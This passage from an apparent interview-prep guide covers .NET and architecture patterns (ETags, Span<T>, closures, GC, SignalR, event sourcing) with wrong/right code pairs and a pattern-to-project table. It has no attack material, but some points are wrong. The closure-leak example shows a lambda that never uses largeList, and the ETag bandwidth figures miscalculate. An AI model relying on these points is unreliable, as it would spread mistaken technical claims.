**WHAT BREAKS WITHOUT IT: **Without: every retry creates new record. TTL too short: retry after expiry goes through. Too long: Redis grows.


## **4. ETag for Conditional Requests**

**CONCEPT: **Server returns ETag. Client sends If-None-Match. Unchanged = 304 (no body). Saves bandwidth and serialization.

**SCENARIO: ***5000 users refresh every 30s. Data changes once/hour. Without ETags, bandwidth? With?*

**YOUR PROJECT: **Post Result Dashboard — 50K concurrent

**WHY HERE: **Dashboard data changed rarely but requested constantly. 5000 × 30s × 304 (~1KB) vs 5000 × 30s × 50KB.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
[HttpGet("results/{id}")] public async Task<IActionResult>
Get(int id) {
    var data = await _repo.GetAsync(id);
    return Ok(data);
    // 5000 × 30s × 50KB
    // = 8.3 GB/hour
    // Data changed ONCE this hour.
}
```

**✓ RIGHT**
```csharp
[HttpGet("results/{id}")] public async Task<IActionResult>
Get(int id) {
    var data = await _repo.GetAsync(id);
    var etag = $"\\"{data.Version}\\"";
    if (Request.Headers.IfNoneMatch
    .ToString() == etag)
    return StatusCode(304);
    Response.Headers.ETag = etag;
    return Ok(data);
}
// 5000 × 30s × 304 = 167 MB/hr // 98% bandwidth reduction.
```

**WHAT BREAKS WITHOUT IT: **ETag computation must be cheaper than serialization. Efficient: use DB version, not content hash.


# **.NET INTERNALS**

## **1. Span<T> and Memory<T>**

**CONCEPT: **Span: ref struct, stack-only, zero-copy slicing. Can't be in async, fields, closures. Memory: heap-safe sibling for async.

**SCENARIO: ***Dev uses Span<byte> in async method. Doesn't compile. Switches to byte[] substring. Performance cost?*

**YOUR PROJECT: **Post Result Dashboard — JSON parsing, high-concurrency

**WHY HERE: **System.Text.Json uses Span internally. Understanding Span explains why STJ is faster than Newtonsoft.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public string ParseName(
byte[] json, int start, int len) {
    var slice = new byte[len];
    Array.Copy(json, start, slice,
    0, len);
    return Encoding.UTF8
    .GetString(slice);
    // Allocates new array + copies.
    // 50K req × 10KB = 500MB garbage.
}
```

**✓ RIGHT**
```csharp
public string ParseName(
ReadOnlySpan<byte> json,
int start, int len) {
    var slice = json.Slice(start, len);
    return Encoding.UTF8
    .GetString(slice);
    // No allocation, no copy.
    // Near-zero GC.
}
// Async? Use Memory<byte> instead.
```

**WHAT BREAKS WITHOUT IT: **byte[] substring: O(n) allocation+copy. Span.Slice: O(1), zero alloc. At 50K × 10KB = 500MB garbage vs near-zero.


## **2. Closure Memory Leaks**

**CONCEPT: **Closure captures variables from enclosing scope. Long-lived closure prevents GC. Compiler captures ALL variables in same scope into one class.

**SCENARIO: ***You diagnosed a LINQ closure memory leak via memory dump in the Post Result Dashboard. Walk through how.*

**YOUR PROJECT: **Post Result Dashboard — Memory dump analysis (from resume)

**WHY HERE: **LINQ closure captured reference to large object. Delegate stored long-lived. Memory dump showed GC root chain.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public void Register() {
    var largeList = LoadData(); // 50MB
    var config = LoadConfig();
    _eventBus.Subscribe(evt => {
        Process(evt, config);
    });
    // Lambda captures BOTH variables
    // (same scope = same closure).
    // largeList held forever.
    // 50MB never collected.
}
```

**✓ RIGHT**
```csharp
public void Register() {
    var config = LoadConfig();
    RegisterHandler(config);
}
private void RegisterHandler(
Config config) {
    _eventBus.Subscribe(evt => {
        Process(evt, config);
    });
    // Separate scope: only config
    // captured. largeList not in
    // this scope. GC can collect it.
}
```

**WHAT BREAKS WITHOUT IT: **Lambda using 'x' and another using 'y' in same method = both captured. Long-lived ref to either keeps both alive.


## **3. System.Text.Json vs Newtonsoft**

**CONCEPT: **STJ: allocation-free via Span. Source generators eliminate reflection. 2-5x faster. Newtonsoft: reflection, string alloc, memory buffer.

**SCENARIO: ***50KB at 50K req/s with Newtonsoft. High Gen2. Why does STJ source generators help? Migration breaks?*

**YOUR PROJECT: **Post Result Dashboard — API serialization

**WHY HERE: **Newtonsoft: UTF-16 strings, reflection. STJ: direct UTF-8 stream, source generators compile-time.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
var json = JsonConvert
.SerializeObject(data); // 1. Reflection: find properties // 2. Allocate UTF-16 string // 3. Buffer entire response // 4. Convert to UTF-8 for HTTP // 50K × 50KB = heavy GC // Handles circular refs, // private setters, comments.
```

**✓ RIGHT**
```csharp
[JsonSerializable(typeof(ExamResult))] public partial class AppJsonCtx
: JsonSerializerContext { }
services.ConfigureHttpJsonOptions(
o => o.SerializerOptions
.TypeInfoResolver =
AppJsonCtx.Default); // No reflection at runtime. // Direct UTF-8 stream output. // 2-5x fewer allocations. // BUT: test ALL DTOs for compat.
```

**WHAT BREAKS WITHOUT IT: **Newtonsoft handles circular refs (STJ throws). Newtonsoft deserializes to private setters (STJ doesn't). Comments break STJ. Test every DTO.


## **4. GC Generations and LOH**

**CONCEPT: **Gen0: fast. Gen2: expensive, freezes threads. LOH: >=85KB, collected with Gen2, not compacted by default. ArrayPool avoids LOH.

**SCENARIO: ***API allocates 100KB arrays. Memory climbs. Gen0 low. What's happening?*

**YOUR PROJECT: **Post Result Dashboard — 50K concurrent

**WHY HERE: **100KB > 85KB = LOH. Collected only with Gen2 (expensive). Without ArrayPool, each request creates LOH object.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
var buffer = new byte[102400]; // > 85KB = LOH allocation // LOH collected with Gen2 only // Gen2 = full GC = freeze threads // 50K req × 100KB: //
LOH fills fast //
Gen2 every few seconds //
P99 latency spikes
```

**✓ RIGHT**
```csharp
var buf = ArrayPool<byte>
.Shared.Rent(102400); try {
    Process(buf.AsSpan(0, 102400));
} finally {
    ArrayPool<byte>.Shared.Return(buf);
}
// Same buffer reused. // No LOH allocation. // No Gen2 pressure. // Stable P99 latency.
```

**WHAT BREAKS WITHOUT IT: **LOH not compacted: different-sized allocs = fragmentation. Memory grows despite 'enough' free space.


# **REAL-TIME COMMUNICATION**

## **1. SignalR Scaling with Backplane**

**CONCEPT: **Connections are per-server. Multiple instances = connections split. Backplane (Redis, Azure SignalR Service) forwards across instances.

**SCENARIO: ***5000 clients on 3 instances. Update on Instance 1. Only Instance 1 clients see it. Why? Fix?*

**YOUR PROJECT: **Post Result Dashboard + iCafe (SignalR in boilerplate)

**WHY HERE: **Connections in-memory per server. Redis backplane bridges instances.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
services.AddSignalR(); // Instance 1: 2000 connections // Instance 2: 1500 connections // Instance 3: 1500 connections // Update on Instance 1: //
Only 2000 notified. //
3000 see stale data. // No error. No log. Silent.
```

**✓ RIGHT**
```csharp
services.AddSignalR()
.AddStackExchangeRedis(
connectionString,
o => o.Configuration
.ChannelPrefix =
RedisChannel.Literal("app")); // Or: Azure SignalR Service // All 3 instances share messages. // All 5000 clients notified.
```

**WHAT BREAKS WITHOUT IT: **Without backplane, scaling breaks real-time silently. 2 of 3 users don't get updates. Undetectable in single-instance testing.


## **2. SSE vs WebSocket vs Long Polling**

**CONCEPT: **WebSocket: full-duplex. SSE: server→client only, simpler. Long Polling: highest latency. SignalR negotiates automatically.

**SCENARIO: ***Dashboard needs live updates (server→client). Dev picks WebSocket. Corporate proxy blocks it. What happened?*

**YOUR PROJECT: **Video Streaming Platform + Post Result Dashboard

**WHY HERE: **Transcoding progress: server→client only. SSE sufficient. SignalR's transport negotiation handles proxy automatically.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
var ws = new WebSocket(
'wss://api.example.com/live'); ws.onmessage = (e) =>
update(e.data); // Corporate proxy blocks WS. // Connection fails silently. // No updates. Stale dashboard.
```

**✓ RIGHT**
```csharp
const conn = new signalR
.HubConnectionBuilder()
.withUrl('/live', {
    transport:
    signalR.HttpTransportType
    .WebSockets |
    signalR.HttpTransportType
    .ServerSentEvents |
    signalR.HttpTransportType
    .LongPolling
})
.withAutomaticReconnect()
.build(); // Tries WS → SSE → Polling. // Works through any proxy.
```

**WHAT BREAKS WITHOUT IT: **WebSocket behind non-supporting proxy = failure. Without fallback, feature broken for corporate users.


# **EVENT SOURCING (WOLTERS KLUWER)**

## **1. Store Events, Not State**

**CONCEPT: **Store sequence of events, not current state. Current state = replay events. Append-only. Every change is immutable event.

**SCENARIO: ***Audit needs exact state at any time. Dev suggests CreatedDate/ModifiedDate. Why insufficient?*

**YOUR PROJECT: **HR Data Exposure Platform — Compliance (Wolters Kluwer framing)

**WHY HERE: **CreatedDate/ModifiedDate = only latest state. Event Sourcing stores every transition.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public class Approval {
    public string Status { get; set;
    }
    public DateTime ModifiedDate { get;
    }
    // "What was status at 2:15 PM?"
    // No idea. Only current state.
    // Created + Modified =
    // 2 snapshots out of 50 changes.
}
```

**✓ RIGHT**
```csharp
public class ApprovalAggregate {
    private readonly List<DomainEvent>
    _changes = new();
    public void Approve(string approver)
    {
        Apply(new StepApproved(
        approver, DateTime.UtcNow));
    }
}
// Replay to any point: var state = events
.Where(e => e.Timestamp <= target)
.Aggregate(new Approval(),
(s, e) => s.Apply(e));
```

**WHAT BREAKS WITHOUT IT: **Without ES, 'state at 2:15 PM March 3rd?' needs DB snapshots (expensive). With ES, replay to timestamp.


## **2. Event Store + Projections**

**CONCEPT: **Event Store: append-only source of truth. Projections: materialized views from events. Rebuildable: drop and replay.

**SCENARIO: ***10M events. New compliance report needed that didn't exist when built. Traditional DB = backfill. Event Sourcing?*

**YOUR PROJECT: **HR Data Exposure Platform — Audit and compliance

**WHY HERE: **New report = new projection handler. Replay events. Report populated. No migration, no backfill.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
// Traditional: need historical data // Step 1: Write migration script // Step 2: Backfill from... where? //
Data wasn't captured. // Step 3: Accept historical //
data is lost. // Step 4: Report only works for //
data after migration date.
```

**✓ RIGHT**
```csharp
// Event Sourcing: new projection public class ComplianceProjection
: IEventHandler<StepApproved>,
IEventHandler<AccessGranted> {
    public Task Handle(StepApproved e)
    => BuildReportData(e);
} await _projector.Rebuild(
new ComplianceProjection(),
since: DateTime.UtcNow
.AddDays(-90)); // Full history. Nothing lost.
```

**WHAT BREAKS WITHOUT IT: **Rebuild time: 100M events takes hours without snapshots. Snapshots = periodic checkpoints.


## **3. Event Versioning / Schema Evolution**

**CONCEPT: **Events immutable forever. Schema changes: upcasting (transform old on read), new event type (V2), weak schema. Can't modify stored events.

**SCENARIO: ***2M OrderCreated with 'customerName.' Need 'firstName' + 'lastName.' Can't change stored events. Options?*

**YOUR PROJECT: **Relevant to Wolters Kluwer and DDD systems

**WHY HERE: **In compliance, events are legal record. Upcasting transforms old events on read without modifying stored data.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public record OrderCreated(
string CustomerId,
string FirstName,
// NEW
string LastName);
// NEW // Old events have CustomerName, // not FirstName/LastName. // Replay fails: //
JsonException: missing field // 2M events can't load. // All projections broken.
```

**✓ RIGHT**
```csharp
public class OrderCreatedUpcaster
: IEventUpcaster<OrderCreated> {
    public OrderCreated Upcast(
    JsonElement raw, int version)
    {
        if (version == 1) {
            var name = raw
            .GetProperty("CustomerName")
            .GetString();
            var parts = name.Split(' ');
            return new OrderCreated(
            raw.GetProperty("CustomerId")
            .GetString(),
            parts[0],
            parts.Length > 1
            ? parts[1] : "");
        }
        return Deserialize(raw);
    }
}
// Old events transformed on read.
```

**WHAT BREAKS WITHOUT IT: **Mandatory new field breaks all replay. Projection requires field old events don't have. Without upcasters, can't rebuild projections.


# **QUICK REFERENCE: PATTERN → PROJECT MAPPING**

| **Pattern** | **Project** | **Key Failure Mode** |
| - | - | - |
| **Single Responsibility Principle (SRP)** | Post Result Dashboard — Clean Architecture | Without SRP, a report PDF format change forces redeployment of the comparison engine. At 50K concurrent, redeploying for... |
| **Open/Closed Principle (OCP)** | Post Result Dashboard — Report Generation | Adding HTML export means touching 12 files. Every format change risks breaking PDF. Merge conflict factory.... |
| **Liskov Substitution Principle (LSP)** | HR Data Exposure Platform — Repositories | Runtime exceptions when generic service calls IRepository<T>.Add(). Only surfaces in specific workflow paths — passes ha... |
| **Interface Segregation Principle (ISP)** | Configurable HR Data Exposure Platform | Adding Teams forces recompilation of every service referencing the fat interface, even email-only services.... |
| **Dependency Inversion Principle (DIP)** | Post Result Dashboard — Clean Architecture layers | EF Core 6→8 upgrade touches business rule code. Blast radius is wrong.... |
| **Clean Architecture** | Post Result Dashboard | Without it, Redis caching change risks breaking exam comparison logic. Can't redeploy entire system for a caching policy... |
| **API Gateway Pattern (APIM)** | API Governance Platform + HR Data Exposure Platform | Business logic in APIM: untestable, invisible to monitoring, shadow codebase only infra team understands.... |
| **OData for Configurable Querying** | HR Data Exposure Platform | Unrestricted OData = SQL injection via query composition. One vendor query can bring down DB for all 15,000.... |
| **Microservices vs Modular Monolith** | HR Data Exposure Platform — Bounded Contexts | Premature microservices = distributed monolith. All the latency and failure handling, none of the scalability benefits.... |
| **Aggregate & Aggregate Root** | HR Data Exposure Platform — DDD modeling | Direct access bypasses business rules. In HR, this means unauthorized data exposure. Fix: no repo for ApprovalStep.... |
| **Bounded Context** | HR Data Exposure Platform — Vendor, Approval, Compliance | Compliance adds mandatory 'LastAuditDate', Vendor migrations break. Both teams coordinate deployments around shared sche... |
| **Domain Events (In-Process vs Cross-Boundary)** | HR Data Exposure Platform + Material & Customer Backend | Read model via broker = eventually consistent within own context. User approves, refreshes, sees old status. Within same... |
| **Repository Pattern** | Post Result Dashboard + HR Data Exposure Platform | IQueryable lets callers chain .Include(), .AsNoTracking(). Domain depends on EF Core LINQ translation. Swap to Cosmos = ... |
| **Value Objects** | HR Data Exposure Platform — Domain modeling | Without VOs, 'email is valid' in 5 places. Rule changes, 3 updated. 2 missed silently reject valid emails.... |
| **Anti-Corruption Layer (ACL)** | HR Data Exposure Platform — ETL | Without ACL, Workday field rename cascades through domain, service layer, API contracts. Every external system's instabi... |
| **Unit of Work (EF Core SaveChangesAsync)** | Post Result Dashboard — EF Core with Clean Architecture | 100 SaveChanges = 100 connection leases. Under 50K concurrent, default pool of 100 exhausts. TimeoutException, not SqlEx... |
| **CQRS (Command Query Responsibility Segregation)** | Post Result Dashboard — Comparison reports | Without CQRS in high-read system, every read goes through full domain model with Change Tracker overhead.... |
| **Outbox Pattern** | HR Data Exposure Platform + Material & Customer Backend | Separate transactions: approval committed but no event published. Audit failure.... |
| **Change Tracker Awareness** | Post Result Dashboard — 50K concurrent requests | Without AsNoTracking on reads, every dashboard view allocates entity snapshots never used for writes. GC pressure under ... |
| **Connection Pool Management** | Post Result Dashboard — 50K concurrent design | Sync-over-async blocks ThreadPool thread while holding connection. Both pools exhaust simultaneously. System deadlocks.... |
| **Retry with Exponential Backoff** | Order Reconciliation iPaaS (FMCG Client) | Retrying non-transient = self-inflicted DDoS. 20% 400s × 3 retries = 60% more traffic. Without jitter, thundering herd.... |
| **Circuit Breaker** | Material & Customer Backend — Service Bus integration | Without CB, each retry holds thread for full timeout. 100 requests × 30s = 100 threads blocked. Cascade failure.... |
| **Dead Letter Queue (DLQ) Handling** | Video Streaming Platform — Service Bus/DLQ processing | Unmonitored DLQ = silent data loss. Each message is a video missing or approval event never processed.... |
| **Saga Pattern (Choreography vs Orchestration)** | Material & Customer Backend + HR Data Exposure Platform | Choreography without compensating events = permanent inconsistency.... |
| **Idempotent Consumer** | HR Data Exposure Platform — Cross-boundary events | Without idempotency, every at-least-once delivery is exactly-wrong. Inventory decremented twice, payments charged twice.... |
| **Durable Functions / Orchestration** | Video Streaming Platform — FFmpeg transcoding | Without Durable Functions, failure in step 3 means re-running 1 and 2. For 15K videos, re-transcoding is unacceptable.... |
| **Cache-Aside Pattern** | Post Result Dashboard — Redis Cache | Naive invalidation (delete key) = stampede: 50K simultaneous misses hit DB. Fix: lock-based repopulation or staggered TT... |
| **Output Caching / Response Caching** | Post Result Dashboard | Output caching on user-specific data = User A's response served to User B. Security vulnerability.... |
| **RBAC vs Claims vs Policy-Based Authorization** | HR Data Exposure Platform — Approval-based RBAC | RBAC = role explosion: 10 depts × 5 categories = 100 roles. Adding dept means creating 10 new roles.... |
| **OAuth2 + OIDC Flow Selection** | Post Result Dashboard — SPA Authentication | localStorage + any XSS = attacker reads all tokens. In-memory limits theft to page session.... |
| **Managed Identity (Eliminating Secrets)** | Post Result Dashboard + HR Data Exposure Platform | 'Later' never comes. Connection string in source control, CI logs, dev machines. One compromised laptop = all credential... |
| **JWT Validation — The 5 Checks** | Post Result Dashboard + HR Data Exposure Platform | Any JWT from same tenant accepted. Marketing dashboard token works on HR API with write permissions.... |
| **TDD: Red-Green-Refactor** | Post Result Dashboard + HR Data Exposure Platform — TDD throughout | Tests written after code test implementation details. Refactoring breaks 80% of tests even though behavior unchanged.... |
| **Characterization / Approval Tests** | Relevant to Legacy Monolith scenario | 200 passing LLM tests give false confidence. Tests validated the bug, not the feature.... |
| **Integration Tests with Testcontainers** | Post Result Dashboard — EF Core testing | InMemory hides: transaction rollback, concurrency conflicts, computed columns, query translation. Every one is a prod bu... |
| **Async All the Way** | Post Result Dashboard — 50K concurrent | 100 requests each blocking one thread. Pool grows at 1-2/sec. All blocked, requests queue. 200ms → 30s.... |
| **N+1 Query Detection** | Post Result Dashboard — Performance diagnosis | 100 parents × 5 children = 101 queries instead of 2. At 50K concurrent, millions of unnecessary queries.... |
| **ObjectPool / ArrayPool** | Post Result Dashboard — High-concurrency | Leaked rental = worse than no pooling. Rented arrays may be larger than requested.... |
| **Response Compression** | Post Result Dashboard — Performance fix | Compressing small responses, WebSocket frames, already-compressed content wastes CPU. BREACH attack risk with secrets.... |
| **CI/CD Pipeline Design** | All projects — Azure ADO CI/CD | 45-minute pipeline devs bypass = worse than no pipeline. Code ships untested but everyone believes CI/CD is active.... |
| **Feature Flags / Progressive Rollout** | Post Result Dashboard — Exam comparison updates | Without flags: rollback = redeploy (15-30 min). With flags: rollback = config change, instant. But stale flags = tech de... |
| **Strategy Pattern** | Post Result Dashboard — Report generation | Switch grows quarterly. Each case risks breaking others. Merge conflict magnet.... |
| **Decorator Pattern** | Post Result Dashboard + HR Data Exposure Platform | Without decorators, repo is 30% business, 70% cross-cutting. Can't test business without mocking cache, logger, retry.... |
| **Factory Pattern** | HR Data Exposure Platform — Multi-channel notifications | Without factory, 15 lines copy-pasted 8 places. Add channel, miss 2. Unnoticed for months.... |
| **Mediator Pattern (MediatR)** | HR Data Exposure Platform — Domain events | Confusing MediatR with CQRS signals you don't understand either. Real CQRS has different read/write models.... |
| **Structured Logging with Correlation IDs** | Post Result Dashboard — Application Insights | Without correlation IDs, request touching API → Redis → SQL → Bus = 5 unlinked entries. Timestamp grep doesn't work unde... |
| **Health Checks: Readiness vs Liveness** | Post Result Dashboard — App Service auto-scaling | Health checks testing every dependency = hostage to slowest. Redis 5s = health check 5s = LB thinks unhealthy.... |
| **Optimistic Concurrency (RowVersion)** | Post Result Dashboard — Multi-user editing | Lost update: A fixes attendance, B fixes grades 5s later. B's save overwrites A's fix. Silently wrong.... |
| **Distributed Locking (Redis)** | Post Result Dashboard + HR Data Exposure Platform — Background processing at scale | No lock: duplicate publishing. Lock no TTL: crash = lock forever. TTL too short: expires mid-processing, duplicates agai... |
| **ConfigureAwait(false)** | Post Result Dashboard — Shared library code | Without it in library: WPF calls .Result. Await tries to resume on UI thread. UI blocked. Deadlock.... |
| **ValueTask<T>** | Post Result Dashboard — High-performance reads | Double-await: undefined behavior. Task.WhenAll(vt1, vt2) unsafe. Compiles, passes tests, fails intermittently in prod.... |
| **Strangler Fig Pattern** | iPaaS SOAP-to-REST + API Governance Platform | Full rewrite = 6 months zero features, massive regression. Strangler Fig: endpoint 1 on .NET 8 in week 2.... |
| **Branch by Abstraction** | HR Data Exposure Platform — ETL source migration | Without abstraction: replace means changing 15 files. Bug? Roll back 15 changes. With abstraction: one DI change.... |
| **Blue-Green / Canary Deployment** | Post Result Dashboard — Azure App Service | Unmarked slot settings = production points to staging DB. Users write there. Swap back = those writes lost.... |
| **Transient vs Scoped vs Singleton** | Post Result Dashboard + HR Data Exposure Platform | Request A's tracked entities in B's SaveChanges. Data corruption. Only surfaces under concurrent load.... |
| **Captive Dependency Anti-Pattern** | Post Result Dashboard — DI architecture | Fix is NOT making repo Singleton. Fix: IServiceScopeFactory, new scope per operation.... |
| **Keyed / Named Services (.NET 8)** | HR Data Exposure Platform — Multi-channel notifications | Concrete injection bypasses DI testability. Can't substitute fake without changing constructor.... |
| **IHostedService Silent Failure** | HR Data Exposure Platform + Post Result Dashboard | Most dangerous mode: system looks healthy but outbox messages pile up, events never reach consumers. Hours unnoticed.... |
| **Queue-Based Load Leveling** | Post Result Dashboard — Background report generation | Without queue: 1000 × 30s = 30K thread-seconds. Pool has ~100 threads. All blocked. Dashboard GETs queue behind reports.... |
| **Competing Consumers** | HR Data Exposure Platform — Service Bus consumers | Without sessions: 'AllCompleted' grants access before 'StepApproved' updates trail. Incomplete audit.... |
| **API Versioning** | API Governance Platform — 200+ APIs | Without versioning, rename breaks all 50 simultaneously. 30 don't update. Monday: 30 broken integrations.... |
| **Cursor-Based Pagination** | HR Data Exposure Platform — OData with 15K vendors | Offset + inserts = phantom reads and missed records. In HR, missing employees from compliance query = audit failure.... |
| **Idempotency Keys for POST** | HR Data Exposure Platform — Approval submission | Without: every retry creates new record. TTL too short: retry after expiry goes through. Too long: Redis grows.... |
| **ETag for Conditional Requests** | Post Result Dashboard — 50K concurrent | ETag computation must be cheaper than serialization. Efficient: use DB version, not content hash.... |
| **Span<T> and Memory<T>** | Post Result Dashboard — JSON parsing, high-concurrency | byte[] substring: O(n) allocation+copy. Span.Slice: O(1), zero alloc. At 50K × 10KB = 500MB garbage vs near-zero.... |
| **Closure Memory Leaks** | Post Result Dashboard — Memory dump analysis (from resume) | Lambda using 'x' and another using 'y' in same method = both captured. Long-lived ref to either keeps both alive.... |
| **System.Text.Json vs Newtonsoft** | Post Result Dashboard — API serialization | Newtonsoft handles circular refs (STJ throws). Newtonsoft deserializes to private setters (STJ doesn't). Comments break ... |
| **GC Generations and LOH** | Post Result Dashboard — 50K concurrent | LOH not compacted: different-sized allocs = fragmentation. Memory grows despite 'enough' free space.... |
| **SignalR Scaling with Backplane** | Post Result Dashboard + iCafe (SignalR in boilerplate) | Without backplane, scaling breaks real-time silently. 2 of 3 users don't get updates. Undetectable in single-instance te... |
| **SSE vs WebSocket vs Long Polling** | Video Streaming Platform + Post Result Dashboard | WebSocket behind non-supporting proxy = failure. Without fallback, feature broken for corporate users.... |
| **Store Events, Not State** | HR Data Exposure Platform — Compliance (Wolters Kluwer framing) | Without ES, 'state at 2:15 PM March 3rd?' needs DB snapshots (expensive). With ES, replay to timestamp.... |
| **Event Store + Projections** | HR Data Exposure Platform — Audit and compliance | Rebuild time: 100M events takes hours without snapshots. Snapshots = periodic checkpoints.... |
| **Event Versioning / Schema Evolution** | Relevant to Wolters Kluwer and DDD systems | Mandatory new field breaks all replay. Projection requires field old events don't have. Without upcasters, can't rebuild... |